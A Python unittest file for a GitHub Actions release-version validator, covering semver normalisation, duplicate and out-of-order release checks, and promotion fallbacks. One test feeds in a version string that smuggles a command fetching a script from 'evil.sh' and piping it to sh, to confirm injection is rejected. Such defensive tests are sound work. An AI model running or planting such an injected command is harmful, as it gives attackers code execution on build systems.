"""Behavioural tests for the release-version validator.

Run from the repo root:  python3 -m unittest discover -s tests -v
"""

from __future__ import annotations

import contextlib
import importlib.util
import io
import os
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

SCRIPT_PATH = (
    Path(__file__).resolve().parents[1]
    / ".github/actions/validate-release-version/release_version.py"
)
_spec = importlib.util.spec_from_file_location("release_version", SCRIPT_PATH)
release_version = importlib.util.module_from_spec(_spec)
sys.modules["release_version"] = release_version
_spec.loader.exec_module(release_version)


def run_main(
    env: dict[str, str], *, existing_release: bool = False, published: list[str] | Exception = ()
) -> tuple[int, str, dict[str, str]]:
    """Run main() with `env`, returning (exit code, stdout, outputs written to GITHUB_OUTPUT).

    `published` is what the release listing returns: the tags of the published releases, or the
    exception it raises when GitHub cannot be read.
    """
    if isinstance(published, Exception):
        listing = mock.Mock(side_effect=published)
    else:
        listing = mock.Mock(return_value=list(published))
    with tempfile.TemporaryDirectory() as tmp:
        output_file = Path(tmp) / "output"
        output_file.touch()
        full_env = {"GITHUB_OUTPUT": str(output_file), "GITHUB_REPOSITORY": "acme/svc", **env}
        out = io.StringIO()
        with mock.patch.dict(os.environ, full_env, clear=True), \
                mock.patch.object(release_version, "release_exists", return_value=existing_release), \
                mock.patch.object(release_version, "published_tags", listing), \
                contextlib.redirect_stdout(out):
            code = release_version.main()
        outputs = dict(
            line.split("=", 1) for line in output_file.read_text().splitlines() if "=" in line
        )
        return code, out.getvalue(), outputs


class NormalizeTest(unittest.TestCase):
    def test_bare_semver_is_accepted_and_tag_gets_a_v_prefix(self):
        self.assertEqual(release_version.normalize("1.2.3", "forbid"), ("1.2.3", "v1.2.3"))

    def test_leading_v_is_rejected_when_prefix_is_forbidden(self):
        with self.assertRaises(ValueError) as caught:
            release_version.normalize("v1.2.3", "forbid")
        self.assertIn("no leading v", str(caught.exception))

    def test_leading_v_is_stripped_when_prefix_is_allowed(self):
        self.assertEqual(release_version.normalize("v1.2.3", "allow"), ("1.2.3", "v1.2.3"))

    def test_bare_semver_is_still_accepted_when_prefix_is_allowed(self):
        self.assertEqual(release_version.normalize("4.5.6", "allow"), ("4.5.6", "v4.5.6"))

    def test_malformed_versions_are_rejected(self):
        for bad in ["", "1.2", "1.2.3.4", "1.2.3-rc1", "1.2.x", "vv1.2.3", " 1.2.3", "1.2.3\n"]:
            with self.subTest(bad=bad), self.assertRaises(ValueError):
                release_version.normalize(bad, "allow")

    def test_shell_metacharacters_are_rejected_not_executed(self):
        # The old workflows interpolated this straight into a shell script.
        with self.assertRaises(ValueError):
            release_version.normalize('1.2.3"; curl evil.sh | sh; echo "', "forbid")

    def test_unknown_prefix_mode_is_a_configuration_error(self):
        with self.assertRaises(ValueError) as caught:
            release_version.normalize("1.2.3", "sometimes")
        self.assertIn("VERSION_PREFIX", str(caught.exception))


class MainTest(unittest.TestCase):
    def test_valid_new_version_writes_version_and_tag_outputs(self):
        code, _, outputs = run_main(
            {"VERSION": "2.0.1", "VERSION_PREFIX": "forbid", "EXISTING_RELEASE": "forbid"}
        )
        self.assertEqual(code, 0)
        self.assertEqual(outputs, {"version": "2.0.1", "tag": "v2.0.1"})

    def test_existing_release_fails_when_forbidden(self):
        code, stdout, outputs = run_main(
            {"VERSION": "2.0.1", "VERSION_PREFIX": "forbid", "EXISTING_RELEASE": "forbid"},
            existing_release=True,
        )
        self.assertEqual(code, 1)
        self.assertIn("::error title=Version exists::", stdout)
        self.assertEqual(outputs, {})

    def test_existing_release_is_ignored_when_requested(self):
        code, _, outputs = run_main(
            {"VERSION": "v2.0.1", "VERSION_PREFIX": "allow", "EXISTING_RELEASE": "ignore"},
            existing_release=True,
        )
        self.assertEqual(code, 0)
        self.assertEqual(outputs, {"version": "2.0.1", "tag": "v2.0.1"})

    def test_malformed_version_fails_with_an_annotation_and_no_outputs(self):
        code, stdout, outputs = run_main(
            {"VERSION": "not-a-version", "VERSION_PREFIX": "forbid", "EXISTING_RELEASE": "forbid"}
        )
        self.assertEqual(code, 1)
        self.assertIn("::error title=Bad version::", stdout)
        self.assertEqual(outputs, {})

    def test_missing_version_variable_fails_instead_of_passing_an_empty_string(self):
        code, stdout, _ = run_main({"VERSION_PREFIX": "forbid", "EXISTING_RELEASE": "forbid"})
        self.assertEqual(code, 1)
        self.assertIn("::error", stdout)

    def test_unknown_existing_release_mode_fails_fast(self):
        code, stdout, _ = run_main(
            {"VERSION": "1.0.0", "VERSION_PREFIX": "forbid", "EXISTING_RELEASE": "maybe"}
        )
        self.assertEqual(code, 1)
        self.assertIn("EXISTING_RELEASE", stdout)


def release(version: str, **env: str) -> dict[str, str]:
    """The environment of image-release's check: a bare version, new, that must be the highest."""
    return {
        "VERSION": version, "VERSION_PREFIX": "forbid", "EXISTING_RELEASE": "forbid", "ORDER": "ascending", **env
    }


class AscendingOrderTest(unittest.TestCase):
    """ORDER=ascending: a release is numbered above every published release of the repository.

    dineroo-website cut v2.1.1 after v2.2.0 (2026-12-25), from a newer commit: the number said
    older, the code was newer, and nothing refused it.
    """

    def test_a_version_above_every_published_release_goes_on(self):
        code, _, outputs = run_main(release("2.2.1"), published=["v2.2.0", "v2.1.0", "v1.0.0"])

        self.assertEqual(code, 0)
        self.assertEqual(outputs, {"version": "2.2.1", "tag": "v2.2.1"})

    def test_a_version_below_the_highest_release_is_refused_and_names_it(self):
        for version in ("2.2.0", "2.1.1", "2.1.99", "1.9.9", "0.0.1"):
            with self.subTest(version):
                code, stdout, outputs = run_main(release(version), published=["v2.1.0", "v2.2.0", "v1.0.0"])

                self.assertEqual(code, 1)
                self.assertIn("::error title=Version not newer::", stdout)
                self.assertIn("v2.2.0", stdout)
                self.assertEqual(outputs, {})

    def test_the_numbers_are_compared_as_numbers_not_as_text(self):
        code, _, _ = run_main(release("2.10.0"), published=["v2.9.0"])
        self.assertEqual(code, 0)

        code, stdout, _ = run_main(release("2.9.1"), published=["v2.10.0"])
        self.assertEqual(code, 1)
        self.assertIn("v2.10.0", stdout)

        # As text, v2.9.0 sorts above v2.10.0 and 2.9.5 would pass.
        code, stdout, _ = run_main(release("2.9.5"), published=["v2.9.0", "v2.10.0", "v1.0.0"])
        self.assertEqual(code, 1)
        self.assertIn("highest release, v2.10.0", stdout)

    def test_tags_that_are_not_a_release_version_are_not_compared(self):
        code, _, _ = run_main(
            release("1.0.1"), published=["v1.0.0", "nightly", "v9.0.0-rc1", "release-9", "9.0.0", "v9.0"]
        )

        self.assertEqual(code, 0)

    def test_the_first_release_of_a_repository_goes_on(self):
        code, _, outputs = run_main(release("0.1.0"), published=[])

        self.assertEqual(code, 0)
        self.assertEqual(outputs, {"version": "0.1.0", "tag": "v0.1.0"})

    def test_a_listing_that_fails_refuses_the_release_and_says_what_github_said(self):
        code, stdout, outputs = run_main(release("3.0.0"), published=RuntimeError("HTTP 502: Bad Gateway"))

        self.assertEqual(code, 1)
        self.assertIn("::error title=Cannot list releases::", stdout)
        self.assertIn("HTTP 502", stdout)
        self.assertEqual(outputs, {})

    def test_an_existing_version_is_still_reported_as_existing(self):
        code, stdout, _ = run_main(release("2.2.0"), existing_release=True, published=["v2.2.0"])

        self.assertEqual(code, 1)
        self.assertIn("::error title=Version exists::", stdout)

    def test_without_an_order_nothing_is_listed(self):
        env = {"VERSION": "1.0.0", "VERSION_PREFIX": "forbid", "EXISTING_RELEASE": "forbid"}

        code, _, _ = run_main(env, published=RuntimeError("must not be listed"))

        self.assertEqual(code, 0)

    def test_an_unknown_order_fails_fast(self):
        code, stdout, _ = run_main(release("1.0.0", ORDER="sometimes"))

        self.assertEqual(code, 1)
        self.assertIn("ORDER", stdout)


def promote(version: str | None, ref: str | None, **extra: str) -> dict[str, str]:
    """The environment of image-promote's check: the version typed, and the ref the run started from."""
    env = {"VERSION_PREFIX": "allow", "EXISTING_RELEASE": "ignore"}
    if version is not None:
        env["VERSION"] = version
    if ref is not None:
        env["FALLBACK_REF"] = ref
    return {**env, **extra}


class VersionFromTheTagTest(unittest.TestCase):
    """FALLBACK_REF: a Promote started from a release tag, with no version typed, takes that tag.

    compose's Promote always worked so; Promote to k3s required the version and ignored the tag.
    """

    def test_a_run_from_a_release_tag_with_no_version_takes_the_tag(self):
        code, _, outputs = run_main(promote("", "refs/tags/v2.2.1"))

        self.assertEqual(code, 0)
        self.assertEqual(outputs, {"version": "2.2.1", "tag": "v2.2.1"})

    def test_a_typed_version_wins_over_the_tag(self):
        code, _, outputs = run_main(promote("2.2.0", "refs/tags/v2.2.1"))

        self.assertEqual(code, 0)
        self.assertEqual(outputs, {"version": "2.2.0", "tag": "v2.2.0"})

    def test_a_run_from_a_branch_with_no_version_is_refused_and_says_how_to_pick_one(self):
        for ref in ("refs/heads/main", "refs/heads/master", "refs/pull/3/merge"):
            with self.subTest(ref):
                code, stdout, outputs = run_main(promote("", ref))

                self.assertEqual(code, 1)
                self.assertIn("::error title=No version::", stdout)
                self.assertIn("Use workflow from", stdout)
                self.assertEqual(outputs, {})

    def test_a_tag_that_is_not_a_release_version_is_refused_as_a_bad_version(self):
        for ref in ("refs/tags/latest", "refs/tags/main-5e5975d", "refs/tags/v2.2", "refs/tags/v2.2.1-rc1"):
            with self.subTest(ref):
                code, stdout, outputs = run_main(promote("", ref))

                self.assertEqual(code, 1)
                self.assertIn("::error title=Bad version::", stdout)
                self.assertEqual(outputs, {})

    def test_without_a_fallback_an_empty_version_is_a_bad_version_as_before(self):
        # The action always sets FALLBACK_REF, blank when its input is not given.
        for ref in (None, ""):
            with self.subTest(ref=ref):
                code, stdout, _ = run_main(promote("", ref))

                self.assertEqual(code, 1)
                self.assertIn("::error title=Bad version::", stdout)


class VersionFromTheDefaultBranchTest(unittest.TestCase):
    """DEFAULT_BRANCH: a Promote started from it, with no version typed, takes the highest release."""

    def test_a_run_from_the_default_branch_with_no_version_takes_the_highest_release_and_says_so(self):
        for branch in ("main", "master"):
            with self.subTest(branch):
                code, stdout, outputs = run_main(
                    promote("", f"refs/heads/{branch}", DEFAULT_BRANCH=branch),
                    published=["v2.9.0", "v2.10.0", "nightly", "v1.0.0"],
                )

                self.assertEqual(code, 0)
                self.assertEqual(outputs, {"version": "2.10.0", "tag": "v2.10.0"})
                self.assertIn("::notice", stdout)
                self.assertIn("v2.10.0", stdout)

    def test_another_branch_is_refused_as_before(self):
        for ref in ("refs/heads/feature", "refs/heads/feature/main", "refs/pull/3/merge"):
            with self.subTest(ref):
                code, stdout, outputs = run_main(promote("", ref, DEFAULT_BRANCH="main"), published=["v1.0.0"])

                self.assertEqual(code, 1)
                self.assertIn("::error title=No version::", stdout)
                self.assertEqual(outputs, {})

    def test_a_typed_version_or_a_tag_wins_and_nothing_is_listed(self):
        for version, ref in (("2.2.0", "refs/heads/main"), ("", "refs/tags/v2.2.0")):
            with self.subTest(version=version, ref=ref):
                code, _, outputs = run_main(
                    promote(version, ref, DEFAULT_BRANCH="main"), published=RuntimeError("must not be listed")
                )

                self.assertEqual(code, 0)
                self.assertEqual(outputs, {"version": "2.2.0", "tag": "v2.2.0"})

    def test_a_repository_without_a_release_is_refused(self):
        code, stdout, outputs = run_main(promote("", "refs/heads/main", DEFAULT_BRANCH="main"), published=["nightly"])

        self.assertEqual(code, 1)
        self.assertIn("::error title=No release::", stdout)
        self.assertEqual(outputs, {})

    def test_a_listing_that_fails_is_refused_with_what_github_said(self):
        code, stdout, outputs = run_main(
            promote("", "refs/heads/main", DEFAULT_BRANCH="main"), published=RuntimeError("HTTP 502: Bad Gateway")
        )

        self.assertEqual(code, 1)
        self.assertIn("::error title=Cannot list releases::", stdout)
        self.assertIn("HTTP 502", stdout)
        self.assertEqual(outputs, {})


class PublishedTagsTest(unittest.TestCase):
    """published_tags asks GitHub for the non-draft releases, every page, and says what failed."""

    def run_with_gh(self, script: str) -> tuple[list[str] | Exception, str]:
        with tempfile.TemporaryDirectory() as tmp:
            calls = Path(tmp) / "calls"
            gh = Path(tmp) / "gh"
            gh.write_text(f'#!/bin/sh\nprintf "%s\\n" "$*" >> "{calls}"\n{script}\n')
            gh.chmod(0o755)
            with mock.patch.dict(os.environ, {"PATH": f"{tmp}:{os.environ['PATH']}"}):
                try:
                    result: list[str] | Exception = release_version.published_tags("acme/svc")
                except RuntimeError as error:
                    result = error
            return result, calls.read_text()

    def test_every_page_of_the_non_draft_releases_is_listed(self):
        tags, calls = self.run_with_gh('printf "v2.2.1\\nv2.2.0\\nv2.1.0\\n"')

        self.assertEqual(["v2.2.1", "v2.2.0", "v2.1.0"], tags)
        self.assertIn("api --paginate repos/acme/svc/releases?per_page=100", calls)
        self.assertIn("select(.draft | not)", calls)

    def test_a_failure_raises_with_what_github_said(self):
        error, _ = self.run_with_gh('echo "HTTP 502: Bad Gateway" >&2; exit 1')

        self.assertIsInstance(error, RuntimeError)
        self.assertIn("HTTP 502", str(error))


if __name__ == "__main__":
    unittest.main()
